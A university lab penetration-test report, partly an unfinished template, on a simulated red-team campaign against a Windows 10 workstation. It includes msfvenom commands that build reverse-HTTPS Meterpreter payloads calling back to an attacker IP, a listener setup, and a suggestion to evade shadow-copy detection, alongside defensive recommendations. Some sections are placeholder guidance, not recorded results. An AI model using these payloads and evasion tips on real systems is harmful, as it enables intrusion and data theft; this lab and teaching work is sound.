<html><head></head><body><h1>Penetration Test Report: First Campaign</h1>
<p><strong>Course:</strong> SEC-335
<strong>Date:</strong> October 7, 2026
<strong>Tester:</strong> Trevor Nugent
<strong>Target Host:</strong> Windows 10 Workstation (<code>champuser</code>)
<strong>C2 / Attacker Host:</strong> Kali Linux (<code>10.0.17.23</code>)
<strong>Objective:</strong> Simulate a Red Team operation covering initial access, host enumeration, non-standard data exfiltration, and local privilege escalation, and assess detection coverage.</p>
<hr>
<h2>1. Executive Summary</h2>
<p>This assessment established a foothold on a Windows 10 workstation as a standard user (<code>champuser</code>) using valid credentials, performed host reconnaissance with native Meterpreter modules and a custom enumeration script, exfiltrated the staged data over a non-standard channel to evade web-traffic monitoring, and escalated from standard user to <code>NT AUTHORITY\SYSTEM</code> by abusing the <code>AlwaysInstallElevated</code> misconfiguration. SYSTEM access was validated by creating and listing a Volume Shadow Copy. The findings point to a need for stricter application/installer control (removing <code>AlwaysInstallElevated</code>), encryption and monitoring of staged data, and tighter egress filtering.</p>
<hr>
<h2>2. Methodology</h2>
<h3>Phase 0: RAT Development</h3>
<p><strong>Objective:</strong> Create two RATs using <code>msfvenom</code>'s <code>reverse_https</code> Meterpreter module (no port below 12000) and configure one listener.</p>
<p><strong>Payload generation — RAT #1:</strong></p>
<pre><code class="language-bash">msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.23 LPORT=14384 -f exe -o ratPayload.exe
</code></pre>
<p><strong>Payload generation — RAT #2:</strong>  &lt;!-- [MISSING] see note below --&gt;</p>
<pre><code class="language-bash"># [MISSING — the assignment requires TWO RATs. You documented one (ratPayload.exe).
#  Add your second payload command here, e.g. a different output format/port.
#  Example shape only — replace with the command you actually run:
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.23 LPORT=14385 -f exe -o ratPayload2.exe
</code></pre>
<p><strong>Listener setup (one handler, for the Phase 1 attack):</strong></p>
<pre><code class="language-bash">msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_https
set lhost 10.0.17.23
set lport 14384
exploit        # optionally 'exploit -j' to run as a background job
</code></pre>
<p><strong>Parameter justifications:</strong>  &lt;!-- [FILLED] expanded from your inline comments --&gt;</p>

Parameter | Value | Justification
-- | -- | --
payload | windows/meterpreter/reverse_https | HTTPS-based reverse connection; C2 traffic is wrapped in TLS so it blends with normal encrypted web traffic and resists inspection, making it stealthier than a plain reverse_tcp payload.
LHOST | 10.0.17.23 | The attacker/C2 (Kali) IP the implant calls back to. Must match the handler's LHOST so the beacon reaches the listener.
LPORT | 14384 | High, non-standard port (>12000 per assignment constraint). High ports attract less default scrutiny than well-known ports and satisfy the exercise requirement. The payload's LPORT must match the handler's LPORT.
-f exe | exe | Produces a standalone Windows executable suitable for CLI download-and-run on the target.
-o ratPayload.exe | filename | Output file written for staging on the C2 / delivery to the target.


<p><strong>Detection analysis (what standard rules would likely flag):</strong>  &lt;!-- [FILLED] general guidance; confirm against your rows --&gt;
When you fill the table, assess each execution against common enterprise/Sigma detections. Typical outcomes for this exercise's TTPs:</p>
<ul>
<li><strong>Likely detected:</strong> <code>msiexec.exe</code> installing an <code>.msi</code> from a user-writable/temp path, or an <code>.msi</code> spawning a shell/<code>meterpreter</code>-like child, is a well-covered <code>AlwaysInstallElevated</code>-abuse signature. <code>vssadmin create shadow</code> is also commonly alerted on (shares signatures with ransomware behavior). A CLI download utility (e.g. <code>certutil</code>/<code>bitsadmin</code>) fetching the RAT is frequently flagged.</li>
<li><strong>Potentially undetected:</strong> the RAT's <code>reverse_https</code> C2 beaconing itself, since the traffic is TLS-encrypted and process creation alone doesn't reveal the C2 — network-side detection (JA3/beacon timing) would be needed. SMTP exfil may also evade process-creation rules because the suspicious part is network/content, not a spawned process.</li>
</ul>
<p><strong>One suggested improvement (detection logic or TTP change):</strong>  &lt;!-- [FILLED] pick/confirm --&gt;
Example to adapt: <em>Detection logic</em> — alert on any process whose parent is <code>msiexec.exe</code> running in a SYSTEM context but initiated by a standard-user installer, and remove <code>AlwaysInstallElevated</code> via GPO so the vector is closed outright. <em>Or, TTP change</em> — instead of <code>vssadmin</code> (heavily signatured), use a less-monitored shadow-copy method to reduce the Phase 4 detection footprint. Keep whichever matches what your logs actually showed.</p>
<hr>
<h2>3. Recommendations</h2>
<ol>
<li><strong>Remove <code>AlwaysInstallElevated</code></strong> — set both the HKLM and HKCU registry policy values to <code>0</code> (or unconfigure via GPO). This closes the Phase 4 escalation path entirely.</li>
<li><strong>Application / installer control</strong> — restrict which users can run <code>.msi</code> packages and from where; apply WDAC/AppLocker to block untrusted installers and prevent Office/shells from spawning unexpected children.</li>
<li><strong>Encrypt and monitor staged data</strong> — the Phase 2 staging archive was unencrypted; require encryption for temporary/staged files and monitor home directories for archive creation.</li>
<li><strong>Egress filtering &amp; DLP</strong> — force outbound mail through a monitored relay, block direct SMTP egress from workstations, and apply DLP content inspection to catch archive/sensitive-data exfil.</li>
<li><strong>Detection tuning</strong> — ensure Sysmon + script-block logging are enabled and that Sigma rules cover <code>msiexec</code> abuse, <code>vssadmin</code> shadow creation, and LOLBins (<code>certutil</code>/<code>bitsadmin</code>) used for download.</li>
</ol></body></html>